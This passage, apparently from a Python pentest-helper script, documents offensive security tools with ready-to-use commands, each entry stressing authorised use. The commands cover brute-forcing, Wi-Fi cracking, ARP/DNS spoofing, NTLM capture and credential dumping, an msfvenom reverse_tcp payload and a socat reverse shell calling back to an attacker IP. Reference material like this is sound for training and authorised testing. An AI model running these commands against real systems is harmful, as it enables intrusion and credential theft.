mode: 0 dict, 3 mask/brute, 6/7 hybrid. Rules mutate the wordlist and are where the
real wins come from. Potfile stores cracks between runs.
Docs: hashcat --help · https://hashcat.net/wiki/""")

TOOLS["john"] = dict(pkg="john", title="John the Ripper — CPU password cracker", oneliner="Versatile CPU cracker with handy *2john extractors for many formats.", body="""\
John the Ripper (jumbo) cracks hashes on the CPU and ships dozens of *2john helpers
that turn files (zip, pdf, ssh keys, KeePass, shadow) into crackable hashes. Great when
you have no GPU or an odd format.

  unshadow /etc/passwd /etc/shadow > hashes      # combine into a crackable file
  john hashes                                    # autodetect format, use default wordlist
  john --wordlist=rockyou.txt hashes             # dictionary attack
  john --wordlist=rockyou.txt --rules hashes     # apply mangling rules
  john --format=raw-md5 --wordlist=rockyou.txt hashes   # force a hash format
  zip2john secret.zip > zip.hash && john zip.hash       # crack a password-protected zip
  ssh2john id_rsa > key.hash && john key.hash            # crack an SSH key passphrase
  john --show hashes                              # show cracked passwords

Tab-complete '2john' to see all extractors (pdf2john, keepass2john, ...). For heavy
cracking, extract with *2john here then move the hash to hashcat on a GPU.
Docs: john --help · https://www.openwall.com/john/doc/""")

TOOLS["hashid"] = dict(pkg="hashid", title="hashid — hash type identifier", oneliner="Guesses what algorithm a hash uses, with hashcat/john mode numbers.", body="""\
hashid looks at a hash string and tells you the likely algorithm — and importantly the
hashcat -m number and john format name. Always identify before you try to crack.

  hashid '5f4dcc3b5aa765d61d8327deb882cf99'      # identify a single hash
  hashid -m '5f4dcc3b...'                         # also show the hashcat -m mode
  hashid -j '5f4dcc3b...'                         # also show the john --format name
  hashid -mj hashes.txt                           # identify each hash in a file, with modes

Results are ranked guesses — several algorithms share a length. Use context (where it
came from) to pick. Then feed the mode straight into hashcat -m / john --format.
Docs: hashid -h · https://github.com/psypanda/hashID""")

TOOLS["hydra"] = dict(pkg="hydra", title="Hydra — online login brute forcer", oneliner="Tries username/password combos against live network services.", body="""\
Hydra brute-forces logins against live services (SSH, FTP, HTTP forms, RDP, SMB, and
many more). Online attacks are slow and can lock accounts — only where allowed, and
mind lockout policy.

  hydra -l admin -P rockyou.txt ssh://10.0.0.5           # one user, many passwords, SSH
  hydra -L users.txt -P pass.txt ftp://10.0.0.5          # user list x password list, FTP
  hydra -l admin -P pass.txt 10.0.0.5 http-get /admin    # HTTP basic-auth
  hydra -l admin -P pass.txt 10.0.0.5 http-post-form \\
    '/login:user=^USER^&pass=^PASS^:Invalid'             # HTTP form; 'Invalid' = fail string
  hydra -l admin -P pass.txt rdp://10.0.0.5 -t 1         # RDP (keep threads low)
  hydra -L users.txt -p 'Winter2025!' smb://10.0.0.5     # password spray one password

For http-post-form you give path, the POST body with ^USER^/^PASS^, and a string that
appears on FAILURE. Lower -t on lockout-prone or fragile services. Prefer spraying one
good password across many users over hammering one account.
Docs: hydra -h · man hydra""")

TOOLS["medusa"] = dict(pkg="medusa", title="Medusa — parallel login brute forcer", oneliner="Fast, modular online brute forcer; a Hydra alternative.", body="""\
Medusa is another online login brute-forcer, designed to be fast and highly parallel.
Same ethics and lockout caveats as Hydra; handy as a second opinion or when a module
behaves better here.

  medusa -h 10.0.0.5 -u admin -P rockyou.txt -M ssh      # one user, password list, SSH
  medusa -h 10.0.0.5 -U users.txt -P pass.txt -M ftp     # user x password lists, FTP
  medusa -H hosts.txt -u admin -P pass.txt -M smbnt      # many hosts, SMB
  medusa -d                                              # list available modules
  medusa -h 10.0.0.5 -u admin -P pass.txt -M http -m DIR:/admin

-M selects the module (ssh, ftp, smbnt, http, ...); -d lists them. -t raises
parallelism. As always, respect account-lockout thresholds.
Docs: medusa -h · man medusa""")

TOOLS["ncrack"] = dict(pkg="ncrack", title="Ncrack — network auth cracker (Nmap family)", oneliner="High-speed login cracker that reuses Nmap-style targeting.", body="""\
Ncrack is a network authentication cracker from the Nmap project, tuned for speed and
large scopes. It understands Nmap target syntax, so it fits naturally after an Nmap
scan. Same online-attack cautions apply.

  ncrack -u admin -P rockyou.txt ssh://10.0.0.5          # SSH, one user
  ncrack -U users.txt -P pass.txt 10.0.0.5:22            # user/pass lists on port 22
  ncrack -p 22,3389 -U users.txt -P pass.txt 10.0.0.0/24 # SSH+RDP across a subnet
  ncrack -p 3389 --user admin -P pass.txt 10.0.0.5 -T 3  # RDP, slower timing
  ncrack -iX nmap.xml -U users.txt -P pass.txt           # take targets from Nmap XML

-T0..T5 timing mirrors Nmap. Feeding Nmap XML (-iX) chains recon straight into
credential testing. Keep timing gentle on RDP and lockout-prone services.
Docs: ncrack --help · https://nmap.org/ncrack/""")

TOOLS["cewl"] = dict(pkg="cewl", title="CeWL — custom wordlist generator", oneliner="Spiders a website to build a wordlist from its own words.", body="""\
CeWL crawls a target website and harvests the words on it into a wordlist. Passwords
often echo the organisation's own vocabulary (products, people, slogans), so a
site-derived list cracks far better than a generic one.

  cewl http://10.0.0.5 -w words.txt              # build a wordlist from the site
  cewl http://10.0.0.5 -d 2 -m 6 -w words.txt    # crawl depth 2, min word length 6
  cewl http://10.0.0.5 --with-numbers -w words.txt    # keep words containing digits
  cewl http://10.0.0.5 -e --email_file mails.txt      # also scrape email addresses
  cewl http://10.0.0.5 -a --meta_file meta.txt        # pull author/metadata words

Feed the output to hashcat/john (optionally with rules to add digits/symbols) or to
hydra/wpscan as the password list. -d depth and -m minimum length are the key knobs.
Docs: cewl --help · https://github.com/digininja/CeWL""")

TOOLS["crunch"] = dict(pkg="crunch", title="crunch — pattern wordlist generator", oneliner="Generates wordlists from a charset and length/pattern you define.", body="""\
crunch builds wordlists from rules: a length range, a character set, or a precise mask.
Use it when you know the shape of a password (a known prefix, a fixed length, a PIN)
rather than relying on a generic list.

  crunch 4 4 0123456789 -o pins.txt              # every 4-digit PIN
  crunch 8 8 -o list.txt                         # all 8-char lowercase (huge! usually piped)
  crunch 6 6 -t Pass@%                           # 'Pass@' + one digit (% = digit)
  crunch 8 8 -t secret@@ -o list.txt             # 'secret' + two lowercase (@ = lowercase)
  crunch 6 8 abcABC123 -o list.txt               # lengths 6-8 over a custom charset
  crunch 8 8 -t @@@@%^^^ | hashcat -m 0 hashes.txt   # pipe straight into a cracker

Mask chars: @ lowercase, , uppercase, % digit, ^ symbol. Full brute lists explode in
size fast — prefer masks, or pipe directly into the cracker instead of writing to disk.
Docs: man crunch""")

TOOLS["seclists"] = dict(pkg="seclists", title="SecLists — the wordlist collection", oneliner="Not a tool: the standard library of wordlists every other tool uses.", body="""\
SecLists is the collection of wordlists the other tools consume: usernames, passwords,
web-content/directory names, subdomains, fuzzing payloads and more. Installing it is
what makes gobuster/ffuf/hydra/hashcat useful out of the box.

  ls /usr/share/seclists                         # top-level categories
  ls /usr/share/seclists/Passwords/              # password lists (incl. rockyou)
  gzip -dk /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt.tar.gz  # unpack rockyou
  ls /usr/share/seclists/Discovery/Web-Content/  # directory/file brute lists
  ls /usr/share/seclists/Discovery/DNS/          # subdomain lists
  ls /usr/share/seclists/Usernames/              # username lists

Common picks: Discovery/Web-Content/common.txt and directory-list-2.3-medium.txt for
content discovery; Discovery/DNS/subdomains-top1million-5000.txt for subdomains;
Passwords/Leaked-Databases/rockyou.txt for cracking.
Docs: https://github.com/danielmiessler/SecLists""")

# ============================ WIRELESS ============================
TOOLS["aircrack-ng"] = dict(pkg="aircrack-ng", title="Aircrack-ng — Wi-Fi auditing suite", oneliner="Capture WPA handshakes and crack them; the core Wi-Fi toolkit.", body="""\
Aircrack-ng is a suite: put the card in monitor mode, survey networks, capture a WPA
handshake (by deauthing a client so it reconnects), then crack the handshake offline
against a wordlist. Only on networks you own or are authorised to test.

  sudo airmon-ng start wlan0                     # enable monitor mode -> wlan0mon
  sudo airodump-ng wlan0mon                      # survey: list APs and their channels
  sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon   # capture on one AP
  sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF wlan0mon         # force a reconnect
  aircrack-ng -w rockyou.txt cap-01.cap          # crack the captured handshake
  sudo airmon-ng stop wlan0mon                   # restore normal mode

You need the '>=1 handshake' line in airodump before cracking. WPA/WPA2 cracking is
only as good as your wordlist — a strong passphrase will not fall. For speed, convert
the capture and crack with hashcat (-m 22000).
Docs: https://www.aircrack-ng.org/documentation.html""")

TOOLS["wifite"] = dict(pkg="wifite", title="wifite — automated Wi-Fi attacks", oneliner="Automates the whole capture-and-crack flow across nearby networks.", body="""\
wifite wraps the aircrack-ng/hcx tools into one automated flow: it surveys, captures
handshakes/PMKIDs, (optionally) tries WPS, and cracks — picking sane steps for you.
Fastest way to audit your own networks.

  sudo wifite                                    # scan, then pick targets interactively
  sudo wifite -i wlan0mon                        # use a specific monitor interface
  sudo wifite --wpa                              # only attack WPA networks
  sudo wifite --dict rockyou.txt                 # wordlist for cracking
  sudo wifite --pmkid                            # PMKID attack (no client needed)
  sudo wifite -b AA:BB:CC:DD:EE:FF               # target one BSSID

It puts the card into monitor mode itself. Press Ctrl+C to move from scanning to
selecting targets. Captures are saved so you can crack later with hashcat.
Docs: sudo wifite -h · https://github.com/derv82/wifite2""")

TOOLS["reaver"] = dict(pkg="reaver", title="Reaver — WPS PIN attack", oneliner="Recovers a WPA passphrase via a weak WPS PIN implementation.", body="""\
Reaver attacks WPS: on routers with weak/unlocked WPS it brute-forces the 8-digit PIN
and then recovers the WPA passphrase outright. Works only where WPS is enabled and not
rate-limited. Your own router only.

  sudo wash -i wlan0mon                          # list nearby APs with WPS enabled
  sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv        # attack a target's WPS PIN
  sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -vv   # lock to channel 6
  sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -K 1       # try the Pixie-Dust attack

wash finds WPS-enabled targets first. Many modern routers lock WPS after a few bad
PINs (reaver will report this) — the Pixie-Dust variant (-K) is faster when it applies.
Docs: reaver -h · https://github.com/t6x/reaver-wps-fork-t6x""")

TOOLS["hcxtools"] = dict(pkg="hcxtools", title="hcxtools / hcxdumptool — PMKID capture", oneliner="Grabs WPA PMKID hashes (often clientless) for hashcat.", body="""\
The hcx tools capture WPA material — notably the PMKID, which many APs leak without any
client connected — and convert it into a hashcat-ready hash. A modern, quieter
alternative to deauth-and-capture.

  sudo hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1   # capture PMKID/handshakes
  hcxpcapngtool -o hash.hc22000 dump.pcapng      # convert capture to hashcat 22000 format
  hashcat -m 22000 hash.hc22000 rockyou.txt      # crack it on the GPU
  hcxhashtool -i hash.hc22000 --info             # inspect what was captured

Capture, convert, crack. -m 22000 in hashcat handles both PMKID and EAPOL handshakes.
As always: your own networks, or ones you are authorised to test.
Docs: https://github.com/ZerBea/hcxtools""")

TOOLS["bettercap"] = dict(pkg="bettercap", title="bettercap — MITM & network attack framework", oneliner="Modular tool for sniffing, ARP spoofing, and Wi-Fi/BLE attacks.", body="""\
bettercap is a modular framework for network attacks: ARP spoofing to man-in-the-middle
a LAN, sniffing credentials, DNS spoofing, plus Wi-Fi and Bluetooth modules. Very
capable and very disruptive — authorised networks only.

  sudo bettercap -iface eth0                     # start the interactive session
  # Inside the session:
  net.probe on                                   # discover hosts on the LAN
  net.show                                        # list discovered hosts
  set arp.spoof.targets 10.0.0.5                  # pick a victim
  arp.spoof on                                    # become the man-in-the-middle
  net.sniff on                                    # capture traffic (creds, etc.)
  set dns.spoof.domains example.com; dns.spoof on # spoof DNS answers

  sudo bettercap -iface wlan0mon -eval 'wifi.recon on'   # Wi-Fi recon mode
  # Web UI:  sudo bettercap -caplet http-ui   then browse http://127.0.0.1

'caplets' script sequences of commands. ARP spoofing disrupts the segment — scope it to
specific targets, and turn modules off cleanly when done.
Docs: https://www.bettercap.org/""")

TOOLS["macchanger"] = dict(pkg="macchanger", title="macchanger — MAC address changer", oneliner="Changes an interface's MAC address (randomise or spoof).", body="""\
macchanger changes a network interface's hardware (MAC) address — to randomise it for
privacy, or to match an allowed device during an authorised test. Bring the interface
down first.

  sudo ip link set eth0 down
  sudo macchanger -r eth0                         # random MAC
  sudo macchanger -m 00:11:22:33:44:55 eth0       # set a specific MAC
  sudo macchanger -p eth0                         # restore the original (permanent) MAC
  sudo ip link set eth0 up
  macchanger -s eth0                              # show current and permanent MAC

NetworkManager can revert this; for a lasting change configure it there instead.
Spoofing a MAC to bypass access control is only acceptable within an authorised scope.
Docs: man macchanger""")

# ============================ NETWORK ============================
TOOLS["wireshark"] = dict(pkg="wireshark-qt", title="Wireshark — packet analyser (GUI)", oneliner="Captures and dissects network traffic packet by packet.", body="""\
Wireshark captures live traffic and dissects every packet across hundreds of protocols.
It is how you actually see what is on the wire: cleartext credentials, odd connections,
protocol errors. Capturing needs root or membership of the 'wireshark' group.

  wireshark                                      # GUI: pick an interface, start capturing
  wireshark -i eth0 -k                           # start capturing on eth0 immediately
  wireshark -r capture.pcap                      # open a saved capture

Display filters (the search bar) are the skill:
  http                                           # only HTTP
  ip.addr == 10.0.0.5                            # traffic to/from a host
  tcp.port == 80 && http.request                 # HTTP requests on port 80
  tcp.flags.syn == 1 && tcp.flags.ack == 0       # connection attempts
  frame contains "password"                      # packets containing a string

Right-click a packet -> Follow -> TCP Stream to read a whole conversation. Use the CLI
`tshark` for the same engine in scripts.
Docs: https://www.wireshark.org/docs/""")

TOOLS["tcpdump"] = dict(pkg="tcpdump", title="tcpdump — CLI packet capture", oneliner="Captures and filters packets from the terminal; writes pcaps.", body="""\
tcpdump captures traffic from the command line — perfect on servers with no GUI. Use it
to capture to a file (then open in Wireshark) or to watch filtered traffic live.

  sudo tcpdump -i eth0                           # live capture on eth0
  sudo tcpdump -i eth0 -w cap.pcap               # write to a file for later analysis
  sudo tcpdump -i eth0 -nn                       # don't resolve names/ports (faster, clearer)
  sudo tcpdump -i eth0 host 10.0.0.5             # only traffic to/from a host
  sudo tcpdump -i eth0 port 80                   # only port 80
  sudo tcpdump -i eth0 'tcp port 80 and host 10.0.0.5' -A   # HTTP to a host, show ASCII
  sudo tcpdump -i eth0 -c 100 -w cap.pcap        # stop after 100 packets

BPF filters (host/port/net/tcp/udp, and/or/not) select what to keep. -w saves a pcap;
-A/-X print payloads. Capture with tcpdump on the box, analyse in Wireshark on your own.
Docs: man tcpdump""")

TOOLS["termshark"] = dict(pkg="termshark", title="termshark — Wireshark in the terminal", oneliner="A terminal UI with Wireshark's filters and packet detail.", body="""\
termshark gives you Wireshark's interactive experience — display filters, the packet
detail tree, Follow Stream — entirely in the terminal. Ideal over SSH when you want more
than tcpdump but have no desktop.

  termshark -i eth0                              # live capture on eth0
  termshark -r capture.pcap                      # open a saved pcap
  termshark -i eth0 'tcp port 80'                # start with a capture filter

Type a display filter at the top (same syntax as Wireshark: http, ip.addr == ...).
Arrow keys navigate; Enter expands a packet; it uses tshark underneath so filters match.
Docs: termshark -h · https://termshark.io/""")

TOOLS["responder"] = dict(pkg="responder", title="Responder — LLMNR/NBT-NS poisoner", oneliner="Answers Windows name-resolution requests to capture NTLM hashes.", body="""\
Responder exploits Windows fallback name resolution (LLMNR/NBT-NS/mDNS): when a host
mistypes or can't resolve a name, it broadcasts, and Responder answers 'that's me',
capturing the NetNTLM hash the victim then sends. A staple of internal engagements.

  sudo responder -I eth0                         # listen and poison on eth0 (default)
  sudo responder -I eth0 -wv                     # also start the WPAD rogue proxy, verbose
  sudo responder -I eth0 -A                       # analyse mode: watch only, poison nothing
  # Captured hashes are saved under /usr/share/responder/logs/ (and printed).

Start in -A (analyse) mode first to see what would be poisoned without touching traffic.
Crack captured NetNTLMv2 hashes with hashcat (-m 5600) or relay them with impacket's
ntlmrelayx. Poisoning affects the whole segment — strictly authorised networks only.
Docs: responder -h · https://github.com/lgandx/Responder""")

TOOLS["ettercap"] = dict(pkg="ettercap", title="Ettercap — MITM & sniffing suite", oneliner="Classic ARP-poisoning man-in-the-middle and traffic sniffer.", body="""\
Ettercap performs man-in-the-middle on a LAN (mainly ARP poisoning) and sniffs the
intercepted traffic, with filters to modify it on the fly. Older than bettercap but
still handy. Disruptive — authorised networks only.

  sudo ettercap -T -q -i eth0                    # text UI, quiet, sniff on eth0
  sudo ettercap -T -i eth0 -M arp /10.0.0.5// /10.0.0.1//   # MITM between host and gateway
  sudo ettercap -G                               # graphical UI (guided MITM setup)

In the targeted form, the two /IP// groups are the two ends you sit between (victim and
gateway). It captures cleartext credentials automatically. Stop cleanly so ARP tables
recover. For scripted modern workflows bettercap is usually easier.
Docs: man ettercap""")

TOOLS["socat"] = dict(pkg="socat", title="socat — multipurpose relay", oneliner="Connects any two data streams: port forwards, relays, upgraded shells.", body="""\
socat is netcat's powerful cousin: it bridges two endpoints of almost any type
(sockets, files, pipes, TTYs, TLS). In security work it forwards ports through a
foothold, builds encrypted relays, and upgrades dumb reverse shells to full TTYs.

  socat TCP-LISTEN:8080,fork TCP:10.0.0.9:80     # forward local 8080 -> internal host:80
  socat - TCP:10.0.0.5:80                        # connect to a port (like nc)
  socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash   # (lab) bind shell listener
  # Fully-interactive reverse shell:
  socat file:`tty`,raw,echo=0 TCP-LISTEN:4444    # attacker: upgraded listener
  socat TCP:10.0.0.1:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane  # victim side
  socat OPENSSL-LISTEN:4444,cert=s.pem,verify=0 - # TLS-encrypted listener

The pty/raw options are what make a caught shell behave like a real terminal (arrows,
tab, Ctrl-C). fork handles multiple/repeated connections.
Docs: man socat""")

TOOLS["proxychains"] = dict(pkg="proxychains-ng", title="proxychains-ng — route tools through proxies", oneliner="Forces any program's TCP traffic through a proxy chain (e.g. a pivot).", body="""\
proxychains forces another program's TCP connections through a proxy — typically a SOCKS
proxy you opened through a compromised host, so your tools reach an internal network.
It is how you pivot nmap/smbclient/etc. deeper during an engagement.

  # Set up a SOCKS proxy first, e.g. via SSH:  ssh -D 1080 user@foothold
  # Edit /etc/proxychains.conf -> under [ProxyList] add:  socks5 127.0.0.1 1080
  proxychains nmap -sT -Pn 10.10.0.0/24          # scan the internal net through the pivot
  proxychains curl http://10.10.0.5              # reach an internal web app
  proxychains smbclient -L //10.10.0.5 -N        # enumerate internal SMB

Use TCP connect scans (-sT) and -Pn through proxychains — raw/ICMP scans do not traverse
SOCKS. 'dynamic_chain' in the config tolerates dead proxies; 'proxy_dns' routes lookups.
Docs: man proxychains4 · https://github.com/rofl0r/proxychains-ng""")

TOOLS["tcpreplay"] = dict(pkg="tcpreplay", title="tcpreplay — replay captured packets", oneliner="Resends a pcap onto the wire to test IDS, apps and network gear.", body="""\
tcpreplay re-sends packets from a pcap onto a network interface, at the original or a
chosen speed. Used to test how IDS/IPS, firewalls and applications react to known
traffic, and to reproduce a captured scenario. Replay only into lab networks.

  sudo tcpreplay -i eth0 capture.pcap            # replay at captured timing
  sudo tcpreplay -i eth0 -t capture.pcap         # as fast as possible
  sudo tcpreplay -i eth0 -x 2 capture.pcap       # 2x speed
  sudo tcpreplay -i eth0 -l 0 capture.pcap       # loop forever
  tcpreplay-edit --mtu-trunc -i eth0 capture.pcap   # edit packets while replaying

Replayed traffic has the original addresses; use tcprewrite/tcpreplay-edit to rewrite
them for your lab. Great for firing malware/exploit pcaps at a sensor you are tuning.
Docs: man tcpreplay""")

TOOLS["hping"] = dict(pkg="hping", title="hping3 — custom TCP/IP packet crafter", oneliner="Builds and sends custom packets for probing, tracing and testing.", body="""\
hping3 crafts arbitrary TCP/UDP/ICMP/raw-IP packets. It probes firewall rules, maps
which ports respond how, traceroutes over TCP, and tests how hosts handle odd packets.
Fine-grained control that ping and nmap do not give.

  sudo hping3 -S -p 80 10.0.0.5                  # send SYN packets to port 80
  sudo hping3 -S -p 80 -c 3 10.0.0.5             # just 3 packets (read the flags back)
  sudo hping3 --scan 1-1000 -S 10.0.0.5          # SYN-scan a port range
  sudo hping3 -1 10.0.0.5                        # ICMP ping mode
  sudo hping3 --traceroute -S -p 80 10.0.0.5     # TCP traceroute to port 80
  sudo hping3 -2 -p 53 10.0.0.5                  # UDP mode to port 53

Reading the returned flags (SA = open, RA = closed) tells you port state through
firewalls that drop normal scans. High packet rates can cause load — keep -i/counts sane.
Docs: man hping3""")

# ============================ EXPLOITATION ============================
TOOLS["metasploit"] = dict(pkg="metasploit", title="Metasploit Framework — exploitation platform", oneliner="Search, configure and launch exploits; manage payloads and sessions.", body="""\
Metasploit packages exploits, payloads and post-exploitation modules behind one
console. You search for a module, set its options, run it, and manage the session you
get back. Read what a module does before firing it — exploits can crash the target.

  msfconsole -q                                  # start the console (quiet)
  # Inside msfconsole:
  search type:exploit smb                        # find SMB exploits
  use exploit/windows/smb/ms17_010_eternalblue   # select a module
  info                                           # read what it does and its options
  set RHOSTS 10.0.0.5                             # target
  set LHOST 10.0.0.9                              # your IP for the payload to call back to
  set PAYLOAD windows/x64/meterpreter/reverse_tcp
  check                                          # safe pre-check (where supported)
  exploit                                        # run it
  sessions -l   /   sessions -i 1                 # list / interact with sessions

  msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.9 LPORT=4444 -f exe -o s.exe
  # ^ generate a standalone payload

`check` tells you if a target is likely vulnerable without full exploitation — prefer it
first. In a Meterpreter session: `getuid`, `sysinfo`, `hashdump`, `background`.
Docs: https://docs.metasploit.com/""")

TOOLS["searchsploit"] = dict(pkg="exploitdb", title="searchsploit — offline Exploit-DB search", oneliner="Searches a local copy of Exploit-DB for exploits and PoCs.", body="""\
searchsploit searches a local mirror of Exploit-DB — thousands of public exploits and
proof-of-concepts — offline. After version-detecting a service, look here for a matching
exploit before anything else.

  searchsploit apache 2.4.49                     # find exploits for a product+version
  searchsploit -t wordpress                      # search titles only (less noise)
  searchsploit --cve 2021-41773                  # search by CVE
  searchsploit -x 50383                          # view an exploit (by its EDB id)
  searchsploit -m 50383                          # copy it into the current directory
  searchsploit -p 50383                          # show its full path and copy path to clipboard
  searchsploit nmap -o -w                        # overflow-friendly + web links

Always read and understand an exploit before running it — public PoCs can be wrong,
destructive, or backdoored. Update the DB with `searchsploit -u`.
Docs: searchsploit -h · https://www.exploit-db.com/searchsploit""")

TOOLS["impacket"] = dict(pkg="impacket", title="Impacket — Windows protocol toolkit", oneliner="Scripts for SMB/MSRPC/Kerberos: remote exec, hashes, AD attacks.", body="""\
Impacket is a collection of Python scripts implementing Windows network protocols. It
powers much of Active Directory attacking: remote command execution, dumping secrets,
and Kerberos attacks. Scripts are named <tool>.py (sometimes impacket-<tool>).

  impacket-psexec DOM/user:pass@10.0.0.5         # SYSTEM shell via SMB (psexec-style)
  impacket-wmiexec DOM/user:pass@10.0.0.5        # quieter command exec over WMI
  impacket-secretsdump DOM/user:pass@10.0.0.5    # dump SAM/LSA/NTDS hashes
  impacket-GetNPUsers DOM/ -usersfile users.txt -no-pass   # AS-REP roasting
  impacket-GetUserSPNs DOM/user:pass -request    # Kerberoasting (get crackable tickets)
  impacket-smbserver share . -smb2support        # host a quick SMB share (file transfer)
  impacket-ntlmrelayx -tf targets.txt -smb2support         # relay captured NTLM auth

secretsdump output feeds hashcat; GetNPUsers/GetUserSPNs output are crackable Kerberos
hashes (hashcat -m 18200 / -m 13100). Pass-the-hash: use -hashes LM:NT instead of a pass.
Docs: https://github.com/fortra/impacket""")

TOOLS["netexec"] = dict(pkg="netexec", title="NetExec (nxc) — network execution / AD swiss army knife", oneliner="Sprays creds and runs actions across SMB/WinRM/LDAP at scale.", body="""\
NetExec (the maintained successor to CrackMapExec) validates credentials and runs
actions across many hosts and protocols (SMB, WinRM, LDAP, MSSQL, SSH). It is how you
quickly answer 'where do these creds work, and what can they do?'.

  nxc smb 10.0.0.0/24                            # enumerate SMB hosts (names, signing, OS)
  nxc smb 10.0.0.0/24 -u user -p pass            # test creds across the subnet (spray)
  nxc smb 10.0.0.0/24 -u user -H NTLMHASH        # pass-the-hash instead of a password
  nxc smb 10.0.0.5 -u user -p pass --shares      # list shares you can access
  nxc smb 10.0.0.5 -u user -p pass --sam         # dump local hashes (if admin)
  nxc smb 10.0.0.5 -u user -p pass -x 'whoami'   # run a command (if admin)
  nxc ldap 10.0.0.5 -u user -p pass --users      # enumerate AD users over LDAP
  nxc winrm 10.0.0.5 -u user -p pass             # check WinRM access

A '(Pwn3d!)' tag means that credential has admin on that host. Spraying one password
across many users is lockout-friendlier than brute-forcing one account.
Docs: nxc smb -h · https://www.netexec.wiki/""")

TOOLS["set"] = dict(pkg="set", title="SET — Social-Engineer Toolkit", oneliner="Builds phishing pages and payloads for authorised SE engagements.", body="""\
The Social-Engineer Toolkit automates social-engineering attack setups: cloning a login
page to harvest credentials, generating payload-laden files, and mass-mailer setups. It
is only lawful inside an engagement whose written scope explicitly permits social
engineering of named, consenting targets.

  sudo setoolkit                                 # launch the menu-driven toolkit
  # 1) Social-Engineering Attacks
  #   -> 2) Website Attack Vectors -> 3) Credential Harvester -> 2) Site Cloner
  #   enter your listener IP and the URL to clone; captured creds print to the console.

Everything is menu-driven; follow the prompts. Because it targets people, the bar for
authorisation is higher than for any other tool here: no scope, no SET. Host harvester
pages only on infrastructure you control, and brief/debrief participants per the rules
of engagement.
Docs: https://github.com/trustedsec/social-engineer-toolkit""")

# ============================ REVERSING ============================
TOOLS["ghidra"] = dict(pkg="ghidra", title="Ghidra — decompiler & reverse-engineering suite", oneliner="Disassembles and decompiles binaries into readable C-like code.", body="""\
Ghidra (by the NSA, open source) disassembles a binary and decompiles it into readable
pseudo-C, with cross-references, function graphs and renaming. It is the free heavyweight
for understanding malware and CTF binaries. Analyse untrusted samples in an isolated VM.

  ghidra                                         # launch the GUI
  # Workflow: File -> New Project -> Import the binary -> double-click it ->
  #   say Yes to auto-analysis. Then:
  #   - Symbol Tree / Functions: find 'main' and entry points
  #   - double-click a function -> the Decompile pane shows C-like code
  #   - L to rename a variable/function; ; to add a comment; X for cross-references
  #   - search -> 'For Strings' to find interesting text (passwords, URLs)

Headless mode exists for scripting:
  analyzeHeadless /proj PROJNAME -import ./bin -postScript Script.java

The decompiler pane is the payoff — read it alongside the disassembly. Rename as you go;
good names turn spaghetti into logic. Pair with gdb to confirm behaviour dynamically.
Docs: Help menu · https://ghidra-sre.org/""")

TOOLS["radare2"] = dict(pkg="radare2", title="radare2 — CLI reverse-engineering framework", oneliner="Fast terminal disassembler, debugger and binary editor.", body="""\
radare2 is a scriptable command-line RE framework: disassemble, analyse, debug and patch
binaries without leaving the terminal. Terse but extremely fast once the commands stick.
(Try its friendlier fork 'rizin'/'cutter' for a GUI.)

  r2 ./binary                                    # open a binary
  r2 -d ./binary                                 # open under the debugger
  # Inside r2 (commands are short; append ? for help, e.g. a?):
  aaa                                            # analyse everything (run this first)
  afl                                            # list functions
  s main ; pdf                                   # seek to main, print its disassembly
  iz                                             # strings in the data section
  axt @ sym.foo                                  # who references foo
  VV                                             # visual graph mode (press p to cycle)
  ood ; db main ; dc                             # (debug) reopen, break at main, continue

Mnemonics: a analyse, p print, s seek, d debug, i info, V visual. `pdf` (print
disassembly of function) and `aaa` are your daily drivers. q to quit.
Docs: r2 -h · https://book.rada.re/""")

TOOLS["gdb"] = dict(pkg="gdb", title="GDB — the GNU debugger", oneliner="Runs a program under control: breakpoints, memory, registers.", body="""\
GDB runs a binary under your control so you can watch it execute: set breakpoints,
step, inspect memory and registers, and understand or exploit its behaviour. For
security work, install a plugin like pwndbg or GEF for a far better view.

  gdb ./binary                                   # load a program
  gdb -q ./binary                                # quiet (no banner)
  # Inside gdb:
  break main            (b main)                 # breakpoint at main
  run arg1 arg2         (r)                       # start the program
  info functions                                 # list functions
  disassemble main                               # show its assembly
  stepi / nexti  (si/ni)                          # step one instruction
  continue              (c)                       # resume
  x/20x $rsp                                      # examine 20 words of the stack
  info registers        (i r)                     # register values
  p $rip                                          # print a register/expression

For exploitation, `pattern create`/`pattern offset` (pwndbg/GEF) find the offset that
controls $rip in a buffer overflow. `x/` with formats (x hex, i instr, s string) reads
memory. Tab-completion and `help <cmd>` guide you.
Docs: man gdb · https://sourceware.org/gdb/documentation/""")

TOOLS["ropper"] = dict(pkg="ropper", title="ropper — ROP gadget finder", oneliner="Finds ROP/JOP gadgets and shows a binary's exploit-relevant info.", body="""\
ropper searches a binary for ROP gadgets — short instruction sequences ending in ret —
that you chain to bypass non-executable-stack (NX/DEP) protections in exploitation
challenges. It also reports the binary's security mitigations.

  ropper -f ./binary                             # list all gadgets
  ropper -f ./binary --search 'pop rdi; ret'     # find a specific gadget
  ropper -f ./binary --search 'pop r?i; ret'     # ? is a wildcard
  ropper -f ./binary --type jop                  # jump-oriented gadgets
  ropper -f ./binary --string '/bin/sh'          # locate a string's address
  ropper -f ./binary --info                      # arch, mitigations (NX, PIE, ...)
  ropper -f ./binary --chain execve              # auto-build an execve ROP chain

'pop rdi; ret' style gadgets load arguments for a call (e.g. system). Combine with a
leaked libc base to defeat ASLR. checksec tells you which mitigations you must bypass.
Docs: ropper -h · https://github.com/sashs/Ropper""")

TOOLS["checksec"] = dict(pkg="checksec", title="checksec — binary hardening check", oneliner="Shows which exploit mitigations a binary was compiled with.", body="""\
checksec reports the security mitigations compiled into a binary: NX (non-executable
stack), stack canary, PIE/ASLR, RELRO, Fortify. It is the first thing to run on a
reversing/pwn target — the mitigations decide which exploitation technique you need.

  checksec --file=./binary                       # check one binary
  checksec --file=./binary --format=json         # machine-readable
  checksec --proc=NAME                           # check a running process
  checksec --kernel                              # check the running kernel's protections

Read-out: 'No canary' -> straightforward stack smash; 'NX enabled' -> you need ROP/ret2libc
(see ropper); 'No PIE' -> fixed addresses, easier; 'Partial RELRO' -> GOT overwrite may be
